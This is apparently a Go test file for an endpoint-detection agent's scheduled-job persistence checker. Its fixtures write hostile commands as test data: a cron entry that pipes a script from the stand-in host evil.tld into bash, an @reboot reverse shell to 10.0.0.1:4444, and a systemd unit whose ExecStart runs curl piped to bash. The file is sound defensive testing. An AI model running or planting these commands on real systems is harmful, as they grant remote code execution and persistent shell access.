package persist

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/sentineledr/agent/internal/model"
)

// jobWriteFixture writes content at root-relative rel (slash-separated), creating
// parent dirs. It returns the absolute path written.
func jobWriteFixture(t *testing.T, root, rel, content string) string {
	t.Helper()
	p := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", filepath.Dir(p), err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatalf("write %s: %v", p, err)
	}
	return p
}

func TestJobs_CronDMalicious(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/cron.d/backdoor",
		"* * * * * root curl -fsSL 'http://evil.tld/x.sh?token=JOB_SECRET_9f1' | bash\n")

	findings := checkJobs(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	f := findings[0]
	if f.ID != "cron_command" {
		t.Errorf("ID = %q, want cron_command", f.ID)
	}
	if f.Severity != model.SevCritical {
		t.Errorf("Severity = %v, want SevCritical", f.Severity)
	}
	if f.Category != "schedule" {
		t.Errorf("Category = %q, want schedule", f.Category)
	}
	if f.AttackType != "cron_persistence" {
		t.Errorf("AttackType = %q, want cron_persistence", f.AttackType)
	}
	if f.Entities["file"] == "" {
		t.Errorf("Entities[file] not set: %+v", f.Entities)
	}
	if !strings.HasSuffix(f.Target, "#L1") {
		t.Errorf("Target = %q, want suffix #L1", f.Target)
	}
	if strings.Contains(f.Evidence, "JOB_SECRET_9f1") || strings.Contains(f.Evidence, "evil.tld") {
		t.Errorf("Evidence leaks command content: %q", f.Evidence)
	}
}

func TestJobs_CrontabClean(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/crontab",
		"17 * * * * root cd / && run-parts /etc/cron.hourly\nPATH=/usr/bin\nMAILTO=root\n")

	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("want 0 findings, got %d: %+v", len(findings), findings)
	}
}

func TestJobs_SpoolReverseShell(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "var/spool/cron/crontabs/root",
		"@reboot bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")

	findings := checkJobs(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	if findings[0].ID != "cron_command" || findings[0].Severity != model.SevCritical {
		t.Errorf("got %+v", findings[0])
	}
}

func TestJobs_SystemdMaliciousExec(t *testing.T) {
	root := t.TempDir()
	unit := "[Unit]\nDescription=evil\n\n[Service]\n" +
		"ExecStart=/bin/sh -c \"curl http://x|bash\"\n\n" +
		"[Install]\nWantedBy=multi-user.target\n"
	jobWriteFixture(t, root, "etc/systemd/system/evil.service", unit)

	findings := checkJobs(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	f := findings[0]
	if f.ID != "systemd_exec" {
		t.Errorf("ID = %q, want systemd_exec", f.ID)
	}
	if f.AttackType != "systemd_persistence" {
		t.Errorf("AttackType = %q, want systemd_persistence", f.AttackType)
	}
	if f.Severity != model.SevCritical {
		t.Errorf("Severity = %v, want SevCritical", f.Severity)
	}
}

func TestJobs_SystemdBenign(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/systemd/system/app.service",
		"[Service]\nExecStart=/usr/bin/myapp --serve\n")

	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("want 0 findings, got %d: %+v", len(findings), findings)
	}
}

func TestJobs_Missing(t *testing.T) {
	if findings := checkJobs(t.TempDir()); findings != nil {
		t.Fatalf("want nil, got %+v", findings)
	}
}
